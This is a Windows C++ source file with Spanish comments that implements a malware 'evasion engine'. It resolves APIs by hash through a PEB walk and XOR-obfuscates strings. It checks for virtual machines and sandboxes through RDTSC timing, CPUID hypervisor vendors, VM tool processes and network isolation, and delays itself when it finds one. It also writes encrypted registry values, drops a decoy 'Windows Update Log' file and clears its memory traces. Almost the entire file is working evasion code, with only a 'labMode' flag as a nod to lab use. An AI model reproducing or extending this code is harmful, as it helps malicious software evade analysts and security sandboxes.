#include "../include/EvasionEngine.h"
#include <iostream>
#include <random>
#include <chrono>
#include <intrin.h>
#include <winternl.h>
#include <iphlpapi.h>
#include <tlhelp32.h>
#include <algorithm>
#include <cstring>

// ==================== IMPLEMENTACIÓN DE EvasionEngine ====================

EvasionEngine::EvasionEngine()
    : pLoadLibraryA(nullptr),
      pGetProcAddress(nullptr),
      pVirtualAlloc(nullptr),
      pVirtualProtect(nullptr),
      initialized(false),
      labMode(false) {
}

EvasionEngine::~EvasionEngine() {
    ClearMemoryArtifacts();
}

bool EvasionEngine::Initialize() {
    if (initialized) return true;

    std::cout << "[EVASION] Initializing advanced evasion engine..." << std::endl;

    // Resolver APIs críticas
    if (!ResolveCriticalAPIs()) {
        std::cerr << "[EVASION] Failed to resolve critical APIs" << std::endl;
        return false;
    }

    // Verificar si estamos en entorno emulado (se omite en modo laboratorio)
    if (!labMode && IsEmulatedEnvironment()) {
        std::cout << "[EVASION] Emulated environment detected, adjusting behavior..." << std::endl;
        // Comportamiento más discreto
        ObfuscatedSleep(5000);
    }

    initialized = true;
    std::cout << "[EVASION] Evasion engine initialized successfully" << std::endl;
    return true;
}

// ==================== STRING OBFUSCATION ====================

std::string EvasionEngine::DecryptString(const std::string& encrypted) {
    std::string result = encrypted;
    BYTE key = 0xAA; // Clave simple para XOR

    for (size_t i = 0; i < result.size(); ++i) {
        result[i] ^= key;
        key = (key + 1) % 256; // Clave rotativa
    }

    return result;
}

std::string EvasionEngine::EncryptString(const std::string& plain) {
    return DecryptString(plain); // XOR es simétrico
}

// ==================== API RESOLUTION ====================

FARPROC EvasionEngine::GetAPIAddress(HMODULE hModule, const char* functionName) {
    if (!pGetProcAddress) return nullptr;
    return pGetProcAddress(hModule, functionName);
}

HMODULE EvasionEngine::LoadModuleDynamic(const char* moduleName) {
    if (!pLoadLibraryA) return nullptr;
    return pLoadLibraryA(moduleName);
}

bool EvasionEngine::ResolveCriticalAPIs() {
    // Obtener handle de kernel32 sin usar GetModuleHandle
    HMODULE hKernel32 = GetModuleHandleByHash(KERNEL32_HASH);
    if (!hKernel32) return false;

    // Resolver GetProcAddress primero
    pGetProcAddress = reinterpret_cast<fnGetProcAddress>(
        GetProcAddress(hKernel32, "GetProcAddress"));
    if (!pGetProcAddress) return false;

    // Resolver LoadLibraryA
    pLoadLibraryA = reinterpret_cast<fnLoadLibraryA>(
        pGetProcAddress(hKernel32, "LoadLibraryA"));
    if (!pLoadLibraryA) return false;

    // Resolver VirtualAlloc
    pVirtualAlloc = reinterpret_cast<fnVirtualAlloc>(
        pGetProcAddress(hKernel32, "VirtualAlloc"));
    if (!pVirtualAlloc) return false;

    // Resolver VirtualProtect
    pVirtualProtect = reinterpret_cast<fnVirtualProtect>(
        pGetProcAddress(hKernel32, "VirtualProtect"));
    if (!pVirtualProtect) return false;

    return true;
}

DWORD EvasionEngine::HashString(const char* string) {
    return apihash::Hash(string);
}

namespace {
    // MinGW esconde BaseDllName dentro de Reserved4/Reserved5 en
    // LDR_DATA_TABLE_ENTRY, así que replicamos el layout real de ntdll.
    struct LdrEntryFull {
        LIST_ENTRY InLoadOrderLinks;
        LIST_ENTRY InMemoryOrderLinks;
        LIST_ENTRY InInitializationOrderLinks;
        PVOID DllBase;
        PVOID EntryPoint;
        ULONG SizeOfImage;
        UNICODE_STRING FullDllName;
        UNICODE_STRING BaseDllName;
    };
}

HMODULE EvasionEngine::GetModuleHandleByHash(DWORD hash) {
#ifdef _WIN64
    PPEB peb = reinterpret_cast<PPEB>(__readgsqword(0x60));
#else
    PPEB peb = reinterpret_cast<PPEB>(__readfsdword(0x30));
#endif
    if (!peb || !peb->Ldr) {
        return nullptr;
    }

    PPEB_LDR_DATA ldr = peb->Ldr;
    PLIST_ENTRY listEntry = ldr->InMemoryOrderModuleList.Flink;

    while (listEntry != &ldr->InMemoryOrderModuleList) {
        auto* entry = CONTAINING_RECORD(listEntry, LdrEntryFull, InMemoryOrderLinks);

        // BaseDllName.Length viene en bytes y el buffer no es null-terminated.
        char name[128] = {0};
        const USHORT declared = static_cast<USHORT>(entry->BaseDllName.Length / sizeof(WCHAR));
        const USHORT limit = static_cast<USHORT>(sizeof(name) - 1);
        const USHORT n = (declared < limit) ? declared : limit;

        for (USHORT i = 0; i < n; ++i) {
            WCHAR c = entry->BaseDllName.Buffer[i];
            if (c >= L'a' && c <= L'z') {
                c = static_cast<WCHAR>(c - (L'a' - L'A'));
            }
            name[i] = static_cast<char>(c);
        }
        name[n] = '\0';

        if (name[0] != '\0' && HashString(name) == hash) {
            return reinterpret_cast<HMODULE>(entry->DllBase);
        }

        listEntry = listEntry->Flink;
    }

    return nullptr;
}

// ==================== ANTI-EMULATION AVANZADO ====================

bool EvasionEngine::IsEmulatedEnvironment() {
    if (labMode) {
        return false;   // en laboratorio no se bloquea por heurísticas de entorno
    }
    return CheckTimingAnomalies() ||
           CheckMemoryArtifacts() ||
           CheckHypervisorPresence() ||
           CheckVMArtifacts();
}

bool EvasionEngine::CheckTimingAnomalies() {
    // Técnica 1: Timing de RDTSC
    if (CheckRDTSC()) return true;

    // Técnica 2: Sleep timing
    auto start = std::chrono::high_resolution_clock::now();
    Sleep(100);
    auto end = std::chrono::high_resolution_clock::now();

    auto duration = std::chrono::duration_cast<std::chrono::milliseconds>(end - start);
    if (duration.count() < 50) { // Sleep demasiado rápido = emulación
        return true;
    }

    return false;
}

bool EvasionEngine::CheckMemoryArtifacts() {
    // Verificar artefactos de memoria de VMs
    MEMORYSTATUSEX memInfo;
    memInfo.dwLength = sizeof(MEMORYSTATUSEX);
    GlobalMemoryStatusEx(&memInfo);

    // VMs suelen tener cantidades específicas de RAM
    DWORDLONG totalRAM = memInfo.ullTotalPhys / (1024 * 1024 * 1024); // GB
    if (totalRAM == 1 || totalRAM == 2 || totalRAM == 4 || totalRAM == 8) {
        // Podría ser VM, pero no concluyente
    }

    // Verificar si hay memoria compartida (VMware)
    if (memInfo.ullAvailPhys > memInfo.ullTotalPhys) {
        return true; // Anomalía
    }

    return false;
}

bool EvasionEngine::CheckHypervisorPresence() {
    // Solo CPUID: es la única vía legal desde anillo 3.
    // La comprobación anterior ejecutaba "rdmsr" en modo usuario, lo que provoca
    // una excepción de hardware (#GP -> STATUS_PRIVILEGED_INSTRUCTION) que NO se
    // puede capturar con try/catch y mataba el proceso al arrancar.
    return CheckCPUID();
}

bool EvasionEngine::CheckCPUID() {
    int cpuInfo[4] = {0};

    // CPUID con EAX=1 para features
    __cpuid(cpuInfo, 1);

    // Bit 31 de ECX indica hypervisor presence
    if (cpuInfo[2] & (1 << 31)) {
        return true;
    }

    // CPUID con EAX=0x40000000 para hypervisor vendor
    __cpuid(cpuInfo, 0x40000000);
    if (cpuInfo[0] >= 0x40000000) {
        char vendor[13] = {0};
        memcpy(vendor, &cpuInfo[1], 4);
        memcpy(vendor + 4, &cpuInfo[2], 4);
        memcpy(vendor + 8, &cpuInfo[3], 4);

        if (strcmp(vendor, "VMwareVMware") == 0 ||
            strcmp(vendor, "Microsoft Hv") == 0 ||
            strcmp(vendor, "VBoxVBoxVBox") == 0) {
            return true;
        }
    }

    return false;
}

bool EvasionEngine::CheckRDTSC() {
    // Comparar timing de RDTSC vs QueryPerformanceCounter
    LARGE_INTEGER qpcStart, qpcEnd;
    unsigned long long rdtscStart, rdtscEnd;

    QueryPerformanceCounter(&qpcStart);
    rdtscStart = __rdtsc();
    Sleep(10);
    rdtscEnd = __rdtsc();
    QueryPerformanceCounter(&qpcEnd);

    // Si RDTSC es mucho más rápido que QPC = emulación
    unsigned long long rdtscDiff = rdtscEnd - rdtscStart;
    unsigned long long qpcDiff = qpcEnd.QuadPart - qpcStart.QuadPart;

    if (rdtscDiff > qpcDiff * 1000) { // RDTSC 1000x más rápido
        return true;
    }

    return false;
}

bool EvasionEngine::CheckVMArtifacts() {
    // Verificar procesos de VM
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return false;

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    std::vector<std::string> vmProcesses = {
        "vmtoolsd.exe", "vmwaretray.exe", "vmwareuser.exe",
        "vboxservice.exe", "vboxtray.exe",
        "qemu-ga.exe", "prl_tools.exe"
    };

    bool found = false;
    if (Process32First(hSnapshot, &pe)) {
        do {
            std::string processName = pe.szExeFile;
            std::transform(processName.begin(), processName.end(),
                          processName.begin(), ::tolower);

            for (const auto& vmProc : vmProcesses) {
                if (processName.find(vmProc) != std::string::npos) {
                    found = true;
                    break;
                }
            }
            if (found) break;
        } while (Process32Next(hSnapshot, &pe));
    }

    CloseHandle(hSnapshot);
    return found;
}

// ==================== SLEEP OBFUSCATION ====================

void EvasionEngine::ObfuscatedSleep(DWORD milliseconds) {
    // Técnica: Sleep dividido en múltiples llamadas pequeñas
    DWORD remaining = milliseconds;
    const DWORD chunk = 100; // 100ms chunks

    while (remaining > 0) {
        DWORD sleepTime = (remaining > chunk) ? chunk : remaining;

        // Sleep normal
        Sleep(sleepTime);

        // Actividad dummy para confundir análisis
        volatile int dummy = 0;
        for (int i = 0; i < 1000; ++i) {
            dummy += i % 7;
        }

        remaining -= sleepTime;
    }
}

// ==================== REGISTRY OBFUSCATION ====================

bool EvasionEngine::CreateObfuscatedRegistryKey(HKEY hKey, const char* subKey,
                                               const char* valueName, const char* valueData) {
    HKEY hSubKey;
    LONG result = RegCreateKeyExA(hKey, subKey, 0, NULL,
                                  REG_OPTION_NON_VOLATILE, KEY_WRITE,
                                  NULL, &hSubKey, NULL);

    if (result != ERROR_SUCCESS) return false;

    // Encriptar el valor antes de escribir
    std::string encryptedValue = EncryptString(valueData);

    result = RegSetValueExA(hSubKey, valueName, 0, REG_BINARY,
                           (const BYTE*)encryptedValue.c_str(),
                           encryptedValue.length());

    RegCloseKey(hSubKey);
    return result == ERROR_SUCCESS;
}

// ==================== BEHAVIORAL OBFUSCATION ====================

void EvasionEngine::RandomizeBehavior() {
    // Randomizar timing
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(100, 1000);

    ObfuscatedSleep(dis(gen));
}

void EvasionEngine::MimicLegitimateProcess() {
    // Simular comportamiento de proceso legítimo
    // Ej: operaciones de archivo normales, llamadas API comunes

    // Crear archivo temporal legítimo
    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);

    std::string tempFile = std::string(tempPath) + "temp_log.txt";
    HANDLE hFile = CreateFileA(tempFile.c_str(), GENERIC_WRITE, 0, NULL,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);

    if (hFile != INVALID_HANDLE_VALUE) {
        const char* logData = "Windows Update Log - Normal operation\r\n";
        DWORD written;
        WriteFile(hFile, logData, strlen(logData), &written, NULL);
        CloseHandle(hFile);

        // Borrar después de un tiempo
        ObfuscatedSleep(5000);
        DeleteFileA(tempFile.c_str());
    }
}

// ==================== ANTI-FORENSIC ====================

void EvasionEngine::ClearMemoryArtifacts() {
    // Limpiar strings sensibles de memoria
    // Nota: En C++ esto es limitado, pero podemos intentar

    // Zero out sensitive data
    if (pLoadLibraryA) pLoadLibraryA = nullptr;
    if (pGetProcAddress) pGetProcAddress = nullptr;
    if (pVirtualAlloc) pVirtualAlloc = nullptr;
    if (pVirtualProtect) pVirtualProtect = nullptr;
}

// ==================== NETWORK EVASION ====================

bool EvasionEngine::CheckNetworkIsolation() {
    // Verificar si estamos en red aislada (sandbox)
    MIB_IPFORWARDTABLE* pIpForwardTable = nullptr;
    DWORD dwSize = 0;

    if (GetIpForwardTable(nullptr, &dwSize, FALSE) == ERROR_INSUFFICIENT_BUFFER) {
        pIpForwardTable = (MIB_IPFORWARDTABLE*)malloc(dwSize);
        if (pIpForwardTable) {
            if (GetIpForwardTable(pIpForwardTable, &dwSize, FALSE) == NO_ERROR) {
                // Si no hay rutas de forwarding = aislamiento
                if (pIpForwardTable->dwNumEntries == 0) {
                    free(pIpForwardTable);
                    return true;
                }
            }
            free(pIpForwardTable);
        }
    }

    return false;
}
